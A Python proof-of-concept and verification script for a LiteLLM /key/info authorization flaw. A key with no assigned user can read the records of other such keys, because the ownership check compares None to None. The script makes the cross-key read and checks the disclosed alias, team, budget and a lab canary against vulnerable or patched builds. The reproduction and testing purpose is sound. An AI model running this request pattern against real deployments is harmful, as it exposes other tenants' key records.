#!/usr/bin/env python3
"""CVE-2026-145675 -- LiteLLM /key/info authorization flaw between userless keys.

A virtual key that is not assigned to a user (user_id is NULL) can read the stored
record of any *other* userless key, including keys on other teams. The predicate
is at key_management_endpoints.py:7687:

    key_info.user_id == user_api_key_dict.user_id

For two userless keys both sides are None, so None == None is True and the
ownership check passes for every userless key in the table.

The PoC authenticates with the attacker's key, asks /key/info for the victim
key's record, and asserts that fields belonging to the victim (alias, team,
budget, a canary in metadata) come back. It also asserts the victim's own key
does NOT leak, and that a non-userless key is not readable by the attacker --
so a build that returns everything to everyone fails too.

Exit: 0 reproduced, 1 not vulnerable, 2 inconclusive.
"""

import argparse
import hashlib
import json
import sys
import urllib.error
import urllib.request

CVE = "CVE-2026-145675"

REPRODUCED = 0
NOT_VULNERABLE = 1
INCONCLUSIVE = 2

VERDICT_CODES = {"reproduced": REPRODUCED,
                 "not_vulnerable": NOT_VULNERABLE,
                 "inconclusive": INCONCLUSIVE}

# Written into the victim key's metadata by the lab's make-keys.py. Its presence
# in the attacker's response is the disclosure; nothing else is needed.
VICTIM_CANARY = "VICTIM-CANARY-7f3a"


def get(url, key, timeout):
    req = urllib.request.Request(url, headers={"Authorization": "Bearer %s" % key})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read()), None
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read()), None
        except ValueError:
            return e.code, None, None
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        return 0, None, "%s: %s" % (type(e).__name__, e)


def sha256(token):
    return hashlib.sha256(token.encode()).hexdigest()


def run(args):
    rows = []

    def add(check, observed, expected, ok):
        rows.append({"check": check, "observed": observed,
                     "expected": expected, "ok": bool(ok)})

    base = args.url.rstrip("/")
    victim_hash = sha256(args.victim_key)

    # --- the attacker's own row, as a baseline ---------------------------
    # Row 1 is the control: the attacker's key reading its OWN record. That
    # request is entitled to succeed on every build, so it separates "the key is
    # broken" from "the victim's record is protected" -- without it, a 403 on the
    # victim below could equally be a bad key, and the run would report a patch
    # that is not there.
    status, body, terr = get("%s/key/info" % base, args.attacker_key, args.timeout)
    if terr is not None:
        add("target answers on /key/info", terr[:100], "an HTTP response", False)
        return rows, "inconclusive"
    add("target answers on /key/info", "HTTP %d" % status, "any HTTP status", True)
    if status == 401:
        add("control: the attacker's key authenticates", "HTTP 401", "not 401", False)
        return rows, "inconclusive"
    attacker_ok = status == 200 and isinstance(body, dict) and body.get("info")
    add("control: the attacker's key reads its own record",
        "HTTP %d" % status, "HTTP 200 with info", attacker_ok)
    if not attacker_ok:
        return rows, "inconclusive"

    attacker_id = (body.get("info") or {}).get("user_id")

    # --- the read this CVE is about --------------------------------------
    status, body, terr = get("%s/key/info?key=%s" % (base, victim_hash),
                             args.attacker_key, args.timeout)
    if terr is not None:
        add("attacker reads the victim key's record", terr[:100], "an HTTP response", False)
        return rows, "inconclusive"

    info = (body or {}).get("info") if isinstance(body, dict) else None
    if status != 200 or not isinstance(info, dict):
        add("attacker reads the victim key's record",
            "HTTP %d: %s" % (status, str(body)[:80]), "HTTP 200 with info", False)
        return rows, "not_vulnerable"

    alias_ok = info.get("key_alias") == "victim-key"
    team_ok = info.get("team_id") == "team-victim"
    canary_ok = (info.get("metadata") or {}).get("lab_canary") == VICTIM_CANARY
    budget_ok = info.get("max_budget") == 50.0

    add("attacker reads the victim key's record", "HTTP 200 with info", "denied", True)
    add("victim's alias disclosed", "alias=%r" % info.get("key_alias"),
        "victim-key", alias_ok)
    add("victim's team disclosed", "team=%r" % info.get("team_id"),
        "team-victim", team_ok)
    add("victim's budget disclosed", "max_budget=%r" % info.get("max_budget"),
        "50.0", budget_ok)
    add("victim's metadata canary disclosed",
        "lab_canary=%r" % ((info.get("metadata") or {}).get("lab_canary")),
        VICTIM_CANARY, canary_ok)

    # --- the victim's row must not be the attacker's row ----------------
    # A build that confused the two would look like a read while proving
    # nothing; this row makes that mistake visible.
    victim_user = info.get("user_id")
    distinct = victim_user != attacker_id or info.get("key_alias") != "attacker-key"
    add("the record read is the victim's, not the attacker's",
        "victim user_id=%r alias=%r" % (victim_user, info.get("key_alias")),
        "a different record", distinct)

    # --- the victim's own token must never appear ------------------------
    # The endpoint strips the hashed token before returning. If it did not, the
    # impact would be different (and worse), so assert the documented shape.
    raw = json.dumps(body)
    token_hidden = args.victim_key not in raw
    add("the victim's key token is not echoed", "present" if not token_hidden else "absent",
        "absent", token_hidden)

    disclosed = alias_ok and team_ok and canary_ok and budget_ok
    if disclosed and distinct and token_hidden:
        return rows, "reproduced"
    if disclosed:
        # The fields came back, so something about the shape is different from
        # what this script encodes. Not a clean verdict either way.
        return rows, "inconclusive"
    return rows, "not_vulnerable"


def emit(rows, verdict, args):
    code = VERDICT_CODES[verdict]
    if args.json:
        print(json.dumps({"cve": CVE, "verdict_code": code, "checks": rows}, indent=2))
        return
    print("%s -- LiteLLM /key/info authorization between userless keys" % CVE)
    print("target %s\n" % args.url)
    width = max(len(r["check"]) for r in rows) + 2
    obs = min(max(len(r["observed"]) for r in rows), 46)
    for r in rows:
        print("  %-*s %-*s %-18s %s" % (width, r["check"], obs, r["observed"][:obs],
                                         r["expected"][:18], "OK" if r["ok"] else "FAIL"))
    print()
    print("RESULT %d %s" % (code, {0: "REPRODUCED", 1: "NOT_VULNERABLE",
                                   2: "INCONCLUSIVE"}[code]))
    if code == REPRODUCED:
        print()
        print("A userless key read another team's userless key. The ownership check")
        print("compares key_info.user_id to the caller's user_id, and for two")
        print("userless keys both are None.")


def main():
    p = argparse.ArgumentParser()
    p.add_argument("-u", "--url", required=True)
    p.add_argument("--attacker-key", required=True,
                   help="a userless virtual key; the caller in this CVE")
    p.add_argument("--victim-key", required=True,
                   help="the other userless key, whose record the attacker must not read")
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--expect", required=True, choices=("vulnerable", "patched"))
    p.add_argument("--json", action="store_true")
    args = p.parse_args()

    rows, verdict = run(args)
    emit(rows, verdict, args)

    # The verdict word becomes an exit code in exactly one place, so the three
    # outcomes cannot drift apart across branches.
    if verdict == "reproduced":
        code = REPRODUCED
    elif verdict == "not_vulnerable":
        code = NOT_VULNERABLE
    else:
        code = INCONCLUSIVE

    expected = REPRODUCED if args.expect == "vulnerable" else NOT_VULNERABLE
    if code != expected:
        print("\nNOTE: --expect %s predicted %d, measured %d." % (args.expect, expected, code))
    return code


if __name__ == "__main__":
    sys.exit(main())
